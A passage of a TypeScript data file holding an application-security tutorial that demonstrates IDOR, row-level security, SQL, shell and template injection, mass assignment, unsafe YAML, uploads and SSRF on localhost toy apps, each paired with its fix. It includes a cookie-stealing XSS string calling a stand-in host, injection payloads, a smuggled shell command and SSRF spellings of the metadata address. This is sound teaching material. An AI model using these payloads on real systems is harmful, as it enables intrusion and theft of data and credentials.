import type { Guide } from '../guide-schema'

export const guide: Guide = {
  "slug": "appsec",
  "intro": "This guide teaches application security the way an engineer meets it at work: as a handful of mistakes that keep recurring, each with a mechanism you can run and a fix you can test. You will learn why every byte of a request belongs to the attacker, how authorization bugs such as IDOR and mass assignment slip through logins, how injection, unsafe deserialization and hostile uploads work, how SSRF reaches cloud credentials, what browsers enforce, how to store passwords and verify tokens, why races are security bugs, and how to threat-model and scan without trusting the scanner. Every concept ends in a script with real output, and four labs have you attack your own deliberately vulnerable toy apps on localhost, fix them and write the tests that keep them fixed. It does not cover cryptography beyond passwords and tokens, mobile clients, LLM prompt injection, WAF tuning or compliance, and it never targets systems you do not own.",
  "readingMinutes": 90,
  "sections": [
    {
      "id": "mental-model",
      "title": "The mental model: everything in a request is written by the attacker",
      "blocks": [
        {
          "type": "p",
          "text": "Application security is making software do only what its owner intends, even when the person on the other end of the network is hostile. Almost every vulnerability here is one idea in different clothes: the program treated something it received as trustworthy, and the receiver turned out to be an interpreter, a database, a browser or another server that acted on it. Input is data until you have checked it, and the check has to happen where the data is used, not where it arrived."
        },
        {
          "type": "p",
          "text": "Look at what a web server receives. The path, query string, headers, cookies and body are all bytes written by the client. The attacker does not use a browser, they use `curl` or a script, with any header and any value. The demo below echoes what a server saw while the client claimed to be an administrator in three ways. None of those claims means anything until the server proves them from something it controls, such as a session record it created."
        },
        {
          "type": "code",
          "lang": "python",
          "caption": "echo_app.py. Every value returned here came from the request, so every value is attacker-chosen. Nothing in this app is vulnerable; it only shows what the server cannot know.",
          "source": "from flask import Flask, jsonify, request\n\napp = Flask(__name__)\n\n\n@app.get(\"/echo\")\ndef echo():\n    return jsonify(\n        query=request.args.to_dict(),\n        user_agent=request.headers.get(\"User-Agent\"),\n        forwarded_for=request.headers.get(\"X-Forwarded-For\"),\n        origin=request.headers.get(\"Origin\"),\n        cookie=request.headers.get(\"Cookie\"),\n        role=request.headers.get(\"X-User-Role\"),\n    )"
        },
        {
          "type": "code",
          "lang": "bash",
          "caption": "demos/01-echo.sh. Run from the directory holding echo_app.py with the virtual environment active (setup is in the next callout). The -G flag with --data-urlencode builds the query string.",
          "source": "flask --app echo_app run --port 5190 >/dev/null 2>&1 &\nsleep 1.5\ncurl -s -G http://127.0.0.1:5190/echo \\\n  --data-urlencode 'user_id=1042' --data-urlencode 'is_admin=true' \\\n  -A 'definitely-not-a-browser/9.9' \\\n  -H 'X-Forwarded-For: 10.0.0.1' \\\n  -H 'Origin: https://app.example.com' \\\n  -H 'Cookie: session=anything-i-like' \\\n  -H 'X-User-Role: admin' | python -m json.tool\nkill %1"
        },
        {
          "type": "code",
          "lang": "text",
          "caption": "Real output. The server saw is_admin=true, a role header of admin, a forged forwarded-for address and a made-up cookie. All four are just strings the client typed.",
          "source": "{\n    \"cookie\": \"session=anything-i-like\",\n    \"forwarded_for\": \"10.0.0.1\",\n    \"origin\": \"https://app.example.com\",\n    \"query\": {\n        \"is_admin\": \"true\",\n        \"user_id\": \"1042\"\n    },\n    \"role\": \"admin\",\n    \"user_agent\": \"definitely-not-a-browser/9.9\"\n}"
        },
        {
          "type": "p",
          "text": "The second idea is the **trust boundary**: a line where data passes from a less trusted place to a more trusted one. Internet to API is one, API to database another, your worker to a customer's webhook URL a third, your server to the cloud metadata service a fourth. Every vulnerability class in the OWASP list is a failure at one of these lines, which is why threat modeling starts by drawing them."
        },
        {
          "type": "p",
          "text": "Two words get confused constantly. **Authentication** answers who is calling. **Authorization** answers whether this caller may do this to this object. Most severe real-world bugs are authorization bugs behind a working login. The OWASP Top 10:2025 puts Broken Access Control first, and that edition lists Server-Side Request Forgery inside the same category as a notable weakness."
        },
        {
          "type": "table",
          "caption": "OWASP Top 10:2025 as published at top10.owasp.org, with the section of this guide that teaches each item.",
          "head": [
            "Id",
            "Category (OWASP wording)",
            "Where it is covered"
          ],
          "rows": [
            [
              "A01",
              "Broken Access Control (includes SSRF and CSRF as notable weaknesses)",
              "Access control, SSRF, browser security, Labs 1 and 2"
            ],
            [
              "A02",
              "Security Misconfiguration",
              "Browser security, Tooling, Lab 4"
            ],
            [
              "A03",
              "Software Supply Chain Failures",
              "Tooling, Field troubleshooting"
            ],
            [
              "A04",
              "Cryptographic Failures",
              "Passwords, Sessions and tokens"
            ],
            [
              "A05",
              "Injection",
              "Injection, Input and output handling, Lab 1"
            ],
            [
              "A06",
              "Insecure Design",
              "Threat modeling, Races, Lab 3"
            ],
            [
              "A07",
              "Authentication Failures",
              "Passwords, Sessions and tokens, Lab 4"
            ],
            [
              "A08",
              "Software or Data Integrity Failures",
              "Input and output handling, Sessions and tokens"
            ],
            [
              "A09",
              "Security Logging and Alerting Failures",
              "Threat modeling, Field troubleshooting"
            ],
            [
              "A10",
              "Mishandling of Exceptional Conditions",
              "Fail-closed designs in Access control and Lab 2"
            ]
          ]
        },
        {
          "type": "terms",
          "items": [
            {
              "term": "Trust boundary",
              "meaning": "A point where data moves from a less trusted component to a more trusted one, such as internet to API or app server to database. Checks belong on the trusted side."
            },
            {
              "term": "Authentication",
              "meaning": "Establishing who the caller is, with a password, token or session. It says nothing about what the caller may do."
            },
            {
              "term": "Authorization",
              "meaning": "Deciding whether an authenticated caller may perform an action on a specific object, on the server, for every request."
            },
            {
              "term": "IDOR / BOLA",
              "meaning": "Insecure direct object reference, or broken object level authorization: the server accepts an object identifier without checking the caller owns it."
            },
            {
              "term": "Injection",
              "meaning": "Untrusted input changes the structure of something an interpreter parses, such as SQL, a shell command or a template."
            },
            {
              "term": "SSRF",
              "meaning": "Server-side request forgery: the attacker makes your server send a request from inside your network, often to internal services or the cloud metadata endpoint."
            },
            {
              "term": "XSS and CSRF",
              "meaning": "XSS runs attacker script in your page origin. CSRF makes the victim's browser send a state-changing request to you with their cookies attached."
            },
            {
              "term": "Threat model",
              "meaning": "A short written account of what you protect, who might attack it, where the trust boundaries are, and what you do about each credible threat."
            }
          ]
        },
        {
          "type": "callout",
          "tone": "practice",
          "title": "Practice: the lab rule used throughout",
          "text": "Every attack in this guide runs against a toy application on your own laptop, on `127.0.0.1`, with fake data and fake credentials. Do not point these techniques at a system you do not own; bug bounty programs and penetration tests exist for that, with written permission."
        },
        {
          "type": "callout",
          "tone": "note",
          "title": "Environment used for the outputs",
          "text": "Outputs were captured on macOS with Python 3.12.2, Flask 3.1.3, PyJWT 2.15.1, argon2-cffi 25.1.0, psycopg 3.3.10, pytest 9.2.0, bandit 1.9.4, pip-audit 2.10.1 and Docker 29.0.1 running postgres:16-alpine."
        },
        {
          "type": "code",
          "lang": "bash",
          "caption": "Setup for every demo and lab. Pin the same versions to match the outputs, or accept small differences in messages.",
          "source": "python3.12 -m venv venv\n. venv/bin/activate\npip install 'flask==3.1.3' 'pyjwt==2.15.1' 'cryptography==51.0.1' 'argon2-cffi==25.1.0' \\\n  'psycopg[binary]==3.3.10' 'requests==2.34.2' 'pyyaml==6.0.5' 'pytest==9.2.0' \\\n  'bandit==1.9.4' 'pip-audit==2.10.1'\ndocker pull postgres:16-alpine"
        }
      ]
    },
    {
      "id": "access-control",
      "title": "Access control: authentication, authorization and IDOR",
      "blocks": [
        {
          "type": "p",
          "text": "The most common serious bug in business software: a customer changes `1042` to `1043` in a URL and sees another company's invoice. The server authenticated the caller but never asked whether this caller owns invoice 1043. It is common because every new endpoint needs the check, nobody notices a missing check in review, and scanners cannot see it: they do not know which user owns which row."
        },
        {
          "type": "p",
          "text": "The fix is structural. Every data access takes the caller's identity from the verified session, never from the request, and puts it in the `WHERE` clause, so a forgotten check cannot happen by omission. The demo runs both versions against an in-memory SQLite table: one checks only that the caller is logged in, the other scopes by the session tenant."
        },
        {
          "type": "code",
          "lang": "python",
          "caption": "idor_demo.py. SQLite named parameters (:id, :tenant) are used instead of positional marks so the values travel separately from the SQL text.",
          "source": "import sqlite3\n\ndb = sqlite3.connect(\":memory:\")\ndb.executescript(\"\"\"\nCREATE TABLE invoices (id INTEGER PRIMARY KEY, tenant_id TEXT, total INTEGER);\nINSERT INTO invoices VALUES (1042, 'acme', 900), (1043, 'globex', 250000);\n\"\"\")\n\n\ndef get_invoice_authn_only(invoice_id):\n    return db.execute(\"SELECT id, tenant_id, total FROM invoices WHERE id = :id\", {\"id\": invoice_id}).fetchone()\n\n\ndef get_invoice_scoped(invoice_id, session_tenant):\n    return db.execute(\n        \"SELECT id, tenant_id, total FROM invoices WHERE id = :id AND tenant_id = :tenant\",\n        {\"id\": invoice_id, \"tenant\": session_tenant},\n    ).fetchone()\n\n\nprint(\"acme asks for 1043, authentication-only check:\", get_invoice_authn_only(1043))\nprint(\"acme asks for 1043, scoped by session tenant :\", get_invoice_scoped(1043, \"acme\"))\nprint(\"acme asks for 1042, scoped by session tenant :\", get_invoice_scoped(1042, \"acme\"))"
        },
        {
          "type": "code",
          "lang": "bash",
          "caption": "demos/02-idor.sh",
          "source": "python idor_demo.py"
        },
        {
          "type": "code",
          "lang": "text",
          "caption": "Real output. The scoped query returns nothing for the other tenant's invoice, which the handler should turn into a 404.",
          "source": "acme asks for 1043, authentication-only check: (1043, 'globex', 250000)\nacme asks for 1043, scoped by session tenant : None\nacme asks for 1042, scoped by session tenant : (1042, 'acme', 900)"
        },
        {
          "type": "p",
          "text": "Return 404, not 403, for objects outside the caller's scope: a 403 confirms the object exists and lets attackers enumerate IDs. UUIDs make guessing harder, but a leaked UUID is still a working key. The only real control is the ownership check."
        },
        {
          "type": "p",
          "text": "A second layer makes the check hard to forget. Postgres **row-level security** attaches a policy to a table so the database filters rows for ordinary roles even when the query has no `WHERE` clause. Two details decide whether it works. Table owners and superusers bypass policies unless the table has `FORCE ROW LEVEL SECURITY`, and `BYPASSRLS` roles always bypass, so the application must connect as a separate unprivileged role. And the policy reads a per-request setting, which must fail closed: passing `true` as the second argument of `current_setting` returns NULL instead of raising an error, and `tenant_id = NULL` matches no row."
        },
        {
          "type": "code",
          "lang": "sql",
          "caption": "rls.sql. Run against a throwaway Postgres 16 container (command below). Steps 2 and 4 are the ones to study: no tenant set returns zero rows, and a hand-written query for the other tenant returns zero rows.",
          "source": "CREATE ROLE app_user LOGIN PASSWORD 'app' NOSUPERUSER NOBYPASSRLS;\nCREATE TABLE invoices (id int PRIMARY KEY, tenant_id text NOT NULL, total int);\nINSERT INTO invoices VALUES (1042, 'acme', 900), (1043, 'globex', 250000);\nGRANT SELECT ON invoices TO app_user;\n\nALTER TABLE invoices ENABLE ROW LEVEL SECURITY;\nCREATE POLICY tenant_isolation ON invoices\n  USING (tenant_id = current_setting('app.tenant_id', true));\n\n\\echo '--- 1. superuser bypasses row security entirely'\nSELECT id, tenant_id FROM invoices ORDER BY id;\n\n\\echo '--- 2. app_user, tenant not set: fails closed (NULL matches nothing)'\nSET ROLE app_user;\nSELECT id, tenant_id FROM invoices ORDER BY id;\n\n\\echo '--- 3. app_user, tenant = acme'\nBEGIN;\nSELECT set_config('app.tenant_id', 'acme', true);\nSELECT id, tenant_id FROM invoices ORDER BY id;\nCOMMIT;\n\n\\echo '--- 4. app_user forgets the WHERE clause and asks for the other tenant explicitly'\nBEGIN;\nSELECT set_config('app.tenant_id', 'acme', true);\nSELECT id, tenant_id FROM invoices WHERE id = 1043;\nCOMMIT;\nRESET ROLE;\n\n\\echo '--- 5. table owner without FORCE bypasses the policy'\nCREATE ROLE owner_role LOGIN PASSWORD 'o' NOSUPERUSER;\nALTER TABLE invoices OWNER TO owner_role;\nSET ROLE owner_role;\nSELECT count(*) AS rows_seen_by_owner FROM invoices;\nRESET ROLE;\n\n\\echo '--- 6. same owner after FORCE ROW LEVEL SECURITY'\nALTER TABLE invoices FORCE ROW LEVEL SECURITY;\nSET ROLE owner_role;\nSELECT count(*) AS rows_seen_by_owner FROM invoices;\nRESET ROLE;"
        },
        {
          "type": "code",
          "lang": "bash",
          "caption": "demos/02-rls.sh. Starts Postgres 16 in a container named appsec-pg on port 55432 and pipes the SQL into psql inside it. Remove the container when done: docker rm -f appsec-pg.",
          "source": "docker run -d --rm --name appsec-pg -e POSTGRES_PASSWORD=lab -p 55432:5432 postgres:16-alpine >/dev/null\nuntil docker exec appsec-pg pg_isready -U postgres >/dev/null 2>&1; do sleep 0.5; done\nsleep 1\ndocker exec -i appsec-pg psql -U postgres -v ON_ERROR_STOP=1 -q < rls.sql"
        },
        {
          "type": "code",
          "lang": "text",
          "caption": "Real output. Step 1 shows the superuser bypass, step 5 shows an unprivileged table owner bypassing the policy, and step 6 shows FORCE ROW LEVEL SECURITY closing that gap (zero rows because no tenant is set, which is the fail-closed behaviour).",
          "source": "--- 1. superuser bypasses row security entirely\n  id  | tenant_id \n------+-----------\n 1042 | acme\n 1043 | globex\n(2 rows)\n\n--- 2. app_user, tenant not set: fails closed (NULL matches nothing)\n id | tenant_id \n----+-----------\n(0 rows)\n\n--- 3. app_user, tenant = acme\n set_config \n------------\n acme\n(1 row)\n\n  id  | tenant_id \n------+-----------\n 1042 | acme\n(1 row)\n\n--- 4. app_user forgets the WHERE clause and asks for the other tenant explicitly\n set_config \n------------\n acme\n(1 row)\n\n id | tenant_id \n----+-----------\n(0 rows)\n\n--- 5. table owner without FORCE bypasses the policy\n rows_seen_by_owner \n--------------------\n                  2\n(1 row)\n\n--- 6. same owner after FORCE ROW LEVEL SECURITY\n rows_seen_by_owner \n--------------------\n                  0\n(1 row)"
        },
        {
          "type": "p",
          "text": "A cousin of IDOR is **mass assignment**, where the client sends a field the UI never shows, such as `role`, and the server writes it. The fix is a server-side allowlist of fields each caller may set, built in Lab 1. If the check is not on the server, it does not exist."
        }
      ]
    },
    {
      "id": "injection",
      "title": "Injection: SQL, shell commands and templates",
      "blocks": [
        {
          "type": "p",
          "text": "Injection happens when untrusted input is concatenated into a string that an interpreter then parses as code. The attacker's quote, semicolon or brace changes the structure of the query, command or template, not just a value inside it."
        },
        {
          "type": "p",
          "text": "The fix is to keep code and data in separate channels. For SQL, parameterized queries send the statement first and the values separately, so no value can become syntax; hand-written escaping depends on the exact parser and encoding and fails on the first case you missed. Parameters cannot bind identifiers, so a sort column from the client goes through a fixed allowlist. The same pattern applies elsewhere: pass an argument list and no shell to a subprocess, and pass input to a template as a variable, never as template source. The script below shows all four attacks and fixes with harmless payloads."
        },
        {
          "type": "code",
          "lang": "python",
          "caption": "injection_demo.py. The SQL variants use an f-string (vulnerable) versus named parameters (safe), a sort allowlist, shell=True versus an argument list, and a template built from input versus input passed as a variable.",
          "source": "import sqlite3\nimport subprocess\n\nfrom flask import Flask, render_template_string\n\ndb = sqlite3.connect(\":memory:\")\ndb.executescript(\"\"\"\nCREATE TABLE tasks (id INTEGER PRIMARY KEY, tenant_id TEXT, title TEXT, due_at TEXT);\nCREATE TABLE users (id INTEGER PRIMARY KEY, email TEXT, password_hash TEXT);\nINSERT INTO tasks VALUES (1, 'acme', 'Ship invoices', '2026-01-02'), (2, 'globex', 'Secret merger', '2026-01-01');\nINSERT INTO users VALUES (1, 'ceo@globex.example', '$argon2id$v=19$m=19456,t=2,p=1$...');\n\"\"\")\n\n\ndef search_vulnerable(q, tenant):\n    sql = f\"SELECT id, title FROM tasks WHERE tenant_id = '{tenant}' AND title LIKE '%{q}%'\"\n    return db.execute(sql).fetchall()\n\n\ndef search_safe(q, tenant):\n    sql = \"SELECT id, title FROM tasks WHERE tenant_id = :tenant AND title LIKE :pattern\"\n    return db.execute(sql, {\"tenant\": tenant, \"pattern\": f\"%{q}%\"}).fetchall()\n\n\npayloads = {\n    \"boolean\": \"x%' OR 1=1 --\",\n    \"union\": \"x%' UNION SELECT id, email FROM users --\",\n}\nfor name, q in payloads.items():\n    print(f\"[{name}] vulnerable:\", search_vulnerable(q, \"acme\"))\n    print(f\"[{name}] safe      :\", search_safe(q, \"acme\"))\n\nSORTABLE = {\"due\": \"due_at\", \"title\": \"title\"}\n\n\ndef list_sorted(sort_key):\n    column = SORTABLE.get(sort_key)\n    if column is None:\n        raise ValueError(f\"unsupported sort: {sort_key!r}\")\n    return db.execute(f\"SELECT id, title FROM tasks ORDER BY {column}\").fetchall()\n\n\nprint(\"sort=due   :\", list_sorted(\"due\"))\ntry:\n    list_sorted(\"due_at; DROP TABLE tasks\")\nexcept ValueError as e:\n    print(\"sort=evil  :\", e)\n\nhost = \"x; echo SECOND-COMMAND-RAN\"\nprint(\"--- shell=True\")\nsubprocess.run(f\"echo checking {host}\", shell=True)\nprint(\"--- argument list, no shell\")\nsubprocess.run([\"echo\", \"checking\", host])\n\napp = Flask(__name__)\napp.config[\"SECRET_KEY\"] = \"lab-only-secret\"\nname = \"{{ 7*7 }} {{ config['SECRET_KEY'] }}\"\nwith app.app_context():\n    print(\"--- template built from input:\", render_template_string(\"Hello \" + name))\n    print(\"--- input passed as data     :\", render_template_string(\"Hello {{ n }}\", n=name))"
        },
        {
          "type": "code",
          "lang": "bash",
          "caption": "demos/03-injection.sh. The -u flag keeps output in order when the child process also prints.",
          "source": "python -u injection_demo.py"
        },
        {
          "type": "code",
          "lang": "text",
          "caption": "Real output. The boolean payload widened the tenant filter and the UNION payload returned a user email from a different table through the search box. The safe versions returned nothing, shell=True ran a second command, and the vulnerable template evaluated 7*7 and printed the secret key.",
          "source": "[boolean] vulnerable: [(1, 'Ship invoices'), (2, 'Secret merger')]\n[boolean] safe      : []\n[union] vulnerable: [(1, 'ceo@globex.example')]\n[union] safe      : []\nsort=due   : [(2, 'Secret merger'), (1, 'Ship invoices')]\nsort=evil  : unsupported sort: 'due_at; DROP TABLE tasks'\n--- shell=True\nchecking x\nSECOND-COMMAND-RAN\n--- argument list, no shell\nchecking x; echo SECOND-COMMAND-RAN\n--- template built from input: Hello 49 lab-only-secret\n--- input passed as data     : Hello {{ 7*7 }} {{ config[&#39;SECRET_KEY&#39;] }}"
        },
        {
          "type": "callout",
          "tone": "example",
          "title": "Worked example: reading the UNION payload",
          "text": "The search handler builds `... WHERE tenant_id = 'acme' AND title LIKE '%` + q + `%'`. With q set to `x%' UNION SELECT id, email FROM users --`, the database sees the original query, a second `SELECT` returning two columns, and a `--` that comments out the leftover `%'`. A UNION needs the same column count as the first query, which is why the attacker picked two. Parameterizing the pattern turns the whole payload into a harmless search string."
        },
        {
          "type": "callout",
          "tone": "practice",
          "title": "Practice: ban the pattern, not the instance",
          "text": "Teams that remove injection for good do it with a rule rather than a campaign. A lint or SAST rule rejects string-built SQL and `shell=True` in new code, the query layer exposes only parameterized helpers, and database accounts have no more privilege than the application needs. Least privilege does not stop injection, since a read-only account can still read every row it can see, but it limits what a successful injection can do, which is why the UNION example above is still a data breach under a read-only role."
        }
      ]
    },
    {
      "id": "data-handling",
      "title": "Input, output, mass assignment, deserialization and uploads",
      "blocks": [
        {
          "type": "p",
          "text": "People say 'validate input and escape output' as if they were one idea. **Validation** checks that data matches what the application expects: type, length, range, format, using allowlists at the boundary, rejecting rather than repairing. It cannot be the main injection defence, because legitimate input can look dangerous, like O'Brien or a comment with angle brackets. **Output encoding** handles the dangerous part, which depends on the sink: HTML text, an attribute, a JavaScript string, a URL and a SQL value each need different treatment, so encode at the moment of output, not in storage. The bugs live where someone opts out, with `innerHTML`, `|safe` or `Markup()`; in the DOM, set `textContent`, not `innerHTML`."
        },
        {
          "type": "p",
          "text": "Three more failures appear in almost every review. **Mass assignment**: the server copies every field of the body onto a record. **Insecure deserialization**: untrusted bytes become live objects through a format that can name arbitrary types. **Hostile uploads**: filename, declared type and contents are all attacker-chosen."
        },
        {
          "type": "code",
          "lang": "python",
          "caption": "data_demo.py. Each block is a failure followed by its fix. The yaml demo calls a harmless built-in (divmod) to prove an attacker-named function runs; real payloads name worse ones. The upload check reads magic bytes and never uses the user's path.",
          "source": "import uuid\n\nimport yaml\nfrom markupsafe import escape\nfrom werkzeug.utils import secure_filename\n\ncomment = '<img src=x onerror=\"fetch(\\'//evil.example/c/\\'+document.cookie)\">'\nprint(\"raw HTML sink   :\", comment)\nprint(\"escaped for HTML:\", escape(comment))\n\nuser = {\"id\": 7, \"display_name\": \"Ada\", \"role\": \"member\", \"tenant_id\": \"acme\"}\nbody = {\"display_name\": \"Ada L.\", \"role\": \"admin\", \"tenant_id\": \"globex\"}\n\nassigned = {**user, **body}\nprint(\"mass assignment :\", assigned)\n\nEDITABLE = {\"display_name\", \"avatar_url\"}\nrejected = sorted(set(body) - EDITABLE)\nallowed = {**user, **{k: v for k, v in body.items() if k in EDITABLE}}\nprint(\"allowlisted     :\", allowed, \"| rejected:\", rejected)\n\ndoc = \"!!python/object/apply:builtins.divmod [17, 5]\"\nprint(\"yaml.Loader     :\", yaml.load(doc, Loader=yaml.Loader), \"<- an attacker-named function ran\")\ntry:\n    yaml.safe_load(doc)\nexcept yaml.YAMLError as e:\n    print(\"yaml.safe_load  :\", type(e).__name__, \"-\", str(e).splitlines()[0])\n\nPNG_MAGIC = b\"\\x89PNG\\r\\n\\x1a\\n\"\n\n\ndef accept_upload(filename, content, declared_type):\n    kind = \"png\" if content.startswith(PNG_MAGIC) else None\n    if kind is None:\n        return f\"reject {filename!r}: bytes are not a PNG (declared {declared_type})\"\n    key = f\"{uuid.uuid4().hex}.{kind}\"\n    return f\"store {filename!r} as {key[:8]}...{key[-4:]} (user path never used; cleaned name {secure_filename(filename)!r})\"\n\n\nprint(accept_upload(\"../../etc/cron.d/x.png\", PNG_MAGIC + b\"fake-body\", \"image/png\"))\nprint(accept_upload(\"avatar.png\", b\"<script>alert(1)</script>\", \"image/png\"))"
        },
        {
          "type": "code",
          "lang": "bash",
          "caption": "demos/04-data.sh",
          "source": "python -u data_demo.py"
        },
        {
          "type": "code",
          "lang": "text",
          "caption": "Real output. The storage key in the last two lines is random and changes on every run. The escaped HTML has no live tag left, the allowlist rejected role and tenant_id, safe_load refused the python tag, and the second upload was refused because its bytes are not a PNG even though the declared type said so.",
          "source": "raw HTML sink   : <img src=x onerror=\"fetch('//evil.example/c/'+document.cookie)\">\nescaped for HTML: &lt;img src=x onerror=&#34;fetch(&#39;//evil.example/c/&#39;+document.cookie)&#34;&gt;\nmass assignment : {'id': 7, 'display_name': 'Ada L.', 'role': 'admin', 'tenant_id': 'globex'}\nallowlisted     : {'id': 7, 'display_name': 'Ada L.', 'role': 'member', 'tenant_id': 'acme'} | rejected: ['role', 'tenant_id']\nyaml.Loader     : (3, 2) <- an attacker-named function ran\nyaml.safe_load  : ConstructorError - could not determine a constructor for the tag 'tag:yaml.org,2002:python/object/apply:builtins.divmod'\nstore '../../etc/cron.d/x.png' as 208cd13e....png (user path never used; cleaned name 'etc_cron.d_x.png')\nreject 'avatar.png': bytes are not a PNG (declared image/png)"
        },
        {
          "type": "p",
          "text": "For uploads: enforce a size limit at the proxy and in the application and stream the body. Identify the file by its leading bytes against an allowlist, not by extension or Content-Type. Generate your own storage key so `../../etc/cron.d/x` has no effect. Store in object storage and serve from a separate origin with `Content-Disposition: attachment` and `X-Content-Type-Options: nosniff`, so an uploaded HTML or SVG file cannot run script against your origin. For deserialization, parse untrusted input only with data-only formats and validate the result against a schema; `pickle` and PyYAML's full loader can instantiate arbitrary types."
        },
        {
          "type": "callout",
          "tone": "example",
          "title": "Worked example: why the mass-assignment output is a privilege escalation",
          "text": "The stored user is `member` of tenant `acme`. The body sets `role` to `admin` and `tenant_id` to `globex`. The naive merge keeps both, so one request makes a member of one customer an administrator of another customer's tenant. The allowlist keeps only `display_name` and `avatar_url` and reports the rejected names, so attack attempts show up in your logs."
        }
      ]
    },
    {
      "id": "ssrf",
      "title": "SSRF and the cloud metadata service",
      "blocks": [
        {
          "type": "p",
          "text": "Server-side request forgery turns a harmless feature, 'paste a URL and we will fetch a preview', into a request made from inside your network. The server can reach what the attacker cannot: internal admin panels, unauthenticated databases, and on a cloud VM the instance metadata service at `169.254.169.254`, which hands out temporary credentials for the instance's role. One fetched URL can become cloud access."
        },
        {
          "type": "p",
          "text": "AWS's IMDSv2 is session-oriented. A client sends a `PUT` to `/latest/api/token` with a TTL header, receives a token, and sends it in a header on every later `GET`. Per the EC2 documentation, the TTL ranges from one second to six hours, a `PUT` carrying `X-Forwarded-For` is rejected, the default hop limit on the `PUT` response is 1, and when tokens are required a request without a valid one gets `401 - Unauthorized`. A plain-GET SSRF no longer retrieves credentials. It is a safety net, not the control: code execution, or an SSRF that picks method and headers, can still do the two-step handshake."
        },
        {
          "type": "p",
          "text": "The real control is validating the destination, and the validation must compare what the connection will actually reach. A prefix check such as 'starts with 169.254' fails against alternative spellings. The script below resolves each host the way the operating system does, normalises IPv4-mapped IPv6 addresses, and asks `ipaddress` whether every address is public. The OWASP SSRF cheat sheet says the same: prefer allowlists, normalise before comparing, disable automatic redirects, and connect to the address you validated."
        },
        {
          "type": "code",
          "lang": "python",
          "caption": "ssrf_ip_demo.py. A naive prefix check next to a resolve-then-classify check. The last URL needs network access and its addresses will differ on your machine. Short and hex forms such as 127.1 and 0xa9fea9fe depend on the resolver; the macOS resolver accepted them here, and Linux resolvers vary.",
          "source": "import ipaddress\nimport socket\nfrom urllib.parse import urlparse\n\nURLS = [\n    \"http://169.254.169.254/latest/meta-data/\",\n    \"http://2852039166/latest/meta-data/\",\n    \"http://0xa9fea9fe/latest/meta-data/\",\n    \"http://[::ffff:169.254.169.254]/latest/meta-data/\",\n    \"http://127.1/admin\",\n    \"http://localhost/admin\",\n    \"http://allowed.example@10.0.0.5/\",\n    \"http://10.0.0.5#@allowed.example/\",\n    \"https://example.com/\",\n]\n\n\ndef naive_is_blocked(url):\n    return url.startswith(\"http://169.254.\") or url.startswith(\"http://127.0.0.1\")\n\n\ndef resolved_addresses(host):\n    infos = socket.getaddrinfo(host, None, proto=socket.IPPROTO_TCP)\n    return sorted({info[4][0] for info in infos})\n\n\ndef is_public(address):\n    ip = ipaddress.ip_address(address)\n    if ip.version == 6 and ip.ipv4_mapped:\n        ip = ip.ipv4_mapped\n    return ip.is_global\n\n\nfor url in URLS:\n    host = urlparse(url).hostname\n    try:\n        addrs = resolved_addresses(host)\n        verdict = \"ALLOW\" if all(is_public(a) for a in addrs) else \"BLOCK\"\n    except socket.gaierror as e:\n        addrs, verdict = [str(e.args[1])], \"BLOCK\"\n    print(f\"naive={str(naive_is_blocked(url)):5}  resolved-check={verdict:5}  host={host!s:26} -> {addrs}\")"
        },
        {
          "type": "code",
          "lang": "bash",
          "caption": "demos/05-ssrf-ip.sh",
          "source": "python -u ssrf_ip_demo.py"
        },
        {
          "type": "code",
          "lang": "text",
          "caption": "Real output from macOS. The naive check blocked only the one URL spelled exactly as it expected. Decimal, hex, mapped-IPv6, short-form and localhost spellings all resolved to loopback or link-local addresses, and the classifier blocked every one. Credentials in the URL (the @ trick) and the fragment trick also reduce to the real host 10.0.0.5.",
          "source": "naive=True   resolved-check=BLOCK  host=169.254.169.254            -> ['169.254.169.254']\nnaive=False  resolved-check=BLOCK  host=2852039166                 -> ['169.254.169.254']\nnaive=False  resolved-check=BLOCK  host=0xa9fea9fe                 -> ['169.254.169.254']\nnaive=False  resolved-check=BLOCK  host=::ffff:169.254.169.254     -> ['::ffff:169.254.169.254']\nnaive=False  resolved-check=BLOCK  host=127.1                      -> ['127.0.0.1']\nnaive=False  resolved-check=BLOCK  host=localhost                  -> ['127.0.0.1', '::1']\nnaive=False  resolved-check=BLOCK  host=10.0.0.5                   -> ['10.0.0.5']\nnaive=False  resolved-check=BLOCK  host=10.0.0.5                   -> ['10.0.0.5']\nnaive=False  resolved-check=ALLOW  host=example.com                -> ['104.20.23.154', '172.66.147.243', '2606:4700:9765:72db:f276:931:ef6b:ff98']"
        },
        {
          "type": "p",
          "text": "A correct check at validation time is still not enough. If you resolve the name, approve the address, and hand the URL to a client that resolves it again, DNS rebinding can return an internal address the second time. A public URL that answers `302` toward the metadata service is followed without any further check. Lab 2 closes both: resolve once, validate every address, connect to the validated address while keeping the hostname for `Host` and TLS, and handle redirects yourself so every hop is validated."
        },
        {
          "type": "callout",
          "tone": "practice",
          "title": "Practice: contain the fetcher, assume the validation will have a bug",
          "text": "The OWASP cheat sheet recommends network-layer controls on top of application checks. In practice the fetcher runs as its own small service with no database credentials and a role with no permissions, IMDSv2 required, and its only egress path is a forward proxy that denies private, loopback, link-local and metadata ranges. The cheat sheet also says to block the whole 169.254.0.0/16 range, which covers container credential endpoints too."
        }
      ]
    },
    {
      "id": "browser-security",
      "title": "The browser side: XSS, CSRF, cookies, CORS, CSP and HSTS",
      "blocks": [
        {
          "type": "p",
          "text": "Browsers add their own rules, and most vulnerabilities here come from confusing which party enforces which. In **XSS** the attacker's script runs in your origin and has the user's full session: it reads the page, calls your API with their cookies and sends results anywhere. In **CSRF** the attacker cannot run code on your site; they make the victim's browser send a state-changing request to you from another site, and the browser attaches the cookies. The attacker can cause an action but cannot read the response."
        },
        {
          "type": "p",
          "text": "For XSS: encode output by default, avoid raw HTML sinks, sanitise when rich HTML is needed, and add a Content Security Policy. For CSRF: set `SameSite` on the session cookie and verify the request origin on every state-changing request. The OWASP CSRF cheat sheet recommends Fetch Metadata (`Sec-Fetch-Site`) with a mandatory fallback to `Origin` verification for older browsers, synchroniser tokens for stateful apps, and says SameSite does not replace a proper CSRF defence in most deployments. It also warns that XSS can defeat every CSRF mitigation, so XSS comes first."
        },
        {
          "type": "p",
          "text": "Cookie attributes carry much of the load. `HttpOnly` hides the cookie from `document.cookie`, limiting what XSS can steal but not what it can do from inside the page. `Secure` keeps it off plain HTTP. `SameSite=Lax` sends it on top-level cross-site navigations using a safe method but not on cross-site `fetch`, images, frames or form `POST`; `Strict` withholds it from cross-site navigations too; `None` always sends it and requires `Secure`. MDN notes that browsers may apply `Lax` when the attribute is missing, with extra leniency such as allowing `POST` within two minutes of the cookie being set, so declare it explicitly. A `__Host-` cookie is accepted only with `Secure`, `Path=/` and no `Domain`."
        },
        {
